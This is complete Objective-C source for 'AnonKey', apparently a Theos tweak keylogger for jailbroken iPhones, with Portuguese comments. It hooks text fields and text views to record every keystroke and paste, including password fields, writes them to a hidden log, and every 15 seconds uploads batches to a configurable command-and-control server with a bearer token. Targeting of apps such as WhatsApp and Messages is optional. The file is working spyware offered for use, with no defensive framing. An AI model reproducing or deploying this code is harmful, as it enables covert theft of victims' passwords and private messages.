// Tweak.x — AnonKey: keylogger para iOS com jailbreak (Theos/Logos)
// Alvo: iPhone com jailbreak (palera1n/checkm8 iOS 15-17.3.1, Dopamine iOS 15-16)
// Grava em /var/mobile/Library/AnonKey/keys.jsonl e, se houver C2 configurado,
// envia lotes a cada 15 s via HTTPS POST (Authorization: Bearer <token>).
//
// Config (opcional): /var/mobile/Library/Preferences/com.anon.keylogger.plist
//   c2    = "https://seu.host/ingest"
//   token = "mesmo token do c2.py"
//   apps  = ["com.whatsapp", "com.apple.MobileSMS"]   (vazio/ausente = todos)

#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>

static NSString *const kDir = @"/var/mobile/Library/AnonKey";
static NSString *const kLog = @"/var/mobile/Library/AnonKey/keys.jsonl";
static NSString *const kPrefs = @"/var/mobile/Library/Preferences/com.anon.keylogger.plist";

static dispatch_queue_t gQueue;
static NSMutableArray *gBuffer;
static NSString *gC2;
static NSString *gToken;
static NSArray *gApps;

static NSString *ANKNow(void) {
    static NSISO8601DateFormatter *f;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ f = [NSISO8601DateFormatter new]; });
    return [f stringFromDate:[NSDate date]];
}

static void ANKLoadConfig(void) {
    NSDictionary *cfg = [NSDictionary dictionaryWithContentsOfFile:kPrefs] ?: @{};
    gC2 = [cfg[@"c2"] isKindOfClass:[NSString class]] ? cfg[@"c2"] : @"";
    gToken = [cfg[@"token"] isKindOfClass:[NSString class]] ? cfg[@"token"] : @"";
    gApps = [cfg[@"apps"] isKindOfClass:[NSArray class]] ? cfg[@"apps"] : nil;
}

static void ANKAppend(NSString *line) {
    dispatch_async(gQueue, ^{
        NSFileManager *fm = [NSFileManager defaultManager];
        [fm createDirectoryAtPath:kDir withIntermediateDirectories:YES attributes:nil error:nil];
        NSData *d = [[line stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
        if (![fm fileExistsAtPath:kLog]) {
            [d writeToFile:kLog atomically:YES];
            return;
        }
        NSFileHandle *h = [NSFileHandle fileHandleForWritingAtPath:kLog];
        if (!h) return;
        @try {
            [h seekToEndOfFile];
            [h writeData:d];
            [h closeFile];
        } @catch (NSException *e) {}
    });
}

static void ANKFlush(void) {
    if (gC2.length == 0) return;
    NSArray *batch = nil;
    @synchronized (gBuffer) {
        if (gBuffer.count == 0) return;
        batch = [gBuffer copy];
        [gBuffer removeAllObjects];
    }
    NSData *body = [NSJSONSerialization dataWithJSONObject:batch options:0 error:nil];
    if (!body) return;
    NSURL *url = [NSURL URLWithString:gC2];
    if (!url) return;
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    req.HTTPMethod = @"POST";
    [req setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
    [req setValue:[NSString stringWithFormat:@"Bearer %@", gToken] forHTTPHeaderField:@"Authorization"];
    req.HTTPBody = body;
    req.timeoutInterval = 20;
    [[NSURLSession sharedSession] dataTaskWithRequest:req completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
        NSInteger code = [resp isKindOfClass:[NSHTTPURLResponse class]] ? [(NSHTTPURLResponse *)resp statusCode] : 0;
        if (err || code < 200 || code >= 300) {
            @synchronized (gBuffer) {   // falhou: devolve pro buffer (cap 2000)
                for (id rec in batch) {
                    if (gBuffer.count >= 2000) break;
                    [gBuffer addObject:rec];
                }
            }
        }
    }];
}

static void ANKRecord(NSString *kind, id field, NSString *text) {
    if (![text isKindOfClass:[NSString class]] || text.length == 0) return;
    if (![NSThread isMainThread]) return;
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier] ?: @"";
    if (gApps.count > 0 && ![gApps containsObject:bid]) return;

    BOOL secure = NO;
    NSString *hint = @"";
    if ([field isKindOfClass:[UITextField class]]) {
        UITextField *tf = (UITextField *)field;
        secure = tf.isSecureTextEntry;
        hint = tf.placeholder ?: @"";
    }
    NSDictionary *rec = @{
        @"ts": ANKNow(),
        @"app": bid,
        @"kind": kind,
        @"cls": field ? NSStringFromClass([field class]) : @"",
        @"secure": @(secure),
        @"hint": hint,
        @"text": text,
    };
    NSData *jd = [NSJSONSerialization dataWithJSONObject:rec options:0 error:nil];
    if (!jd) return;
    ANKAppend([[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding]);
    @synchronized (gBuffer) {
        if (gBuffer.count < 2000) [gBuffer addObject:rec];
    }
}

%hook UITextField
- (void)insertText:(NSString *)text {
    ANKRecord(@"insert", self, text);
    %orig;
}
- (void)deleteBackward {
    ANKRecord(@"del", self, @"<backspace>");
    %orig;
}
- (void)paste:(id)sender {
    NSString *s = [UIPasteboard generalPasteboard].string;
    if (s.length > 0) ANKRecord(@"paste", self, s);
    %orig;
}
%end

%hook UITextView
- (void)insertText:(NSString *)text {
    ANKRecord(@"insert", self, text);
    %orig;
}
- (void)deleteBackward {
    ANKRecord(@"del", self, @"<backspace>");
    %orig;
}
- (void)paste:(id)sender {
    NSString *s = [UIPasteboard generalPasteboard].string;
    if (s.length > 0) ANKRecord(@"paste", self, s);
    %orig;
}
%end

%ctor {
    gQueue = dispatch_queue_create("com.anon.keylogger.io", DISPATCH_QUEUE_SERIAL);
    gBuffer = [NSMutableArray new];
    ANKLoadConfig();
    dispatch_source_t timer = dispatch_source_create(DISPATCH_SOURCE_TYPE_TIMER, 0, 0,
        dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_BACKGROUND, 0));
    dispatch_source_set_timer(timer, dispatch_time(DISPATCH_TIME_NOW, 15ull * NSEC_PER_SEC),
        15ull * NSEC_PER_SEC, 5ull * NSEC_PER_SEC);
    dispatch_source_set_event_handler(timer, ^{ ANKLoadConfig(); ANKFlush(); });
    dispatch_resume(timer);
}
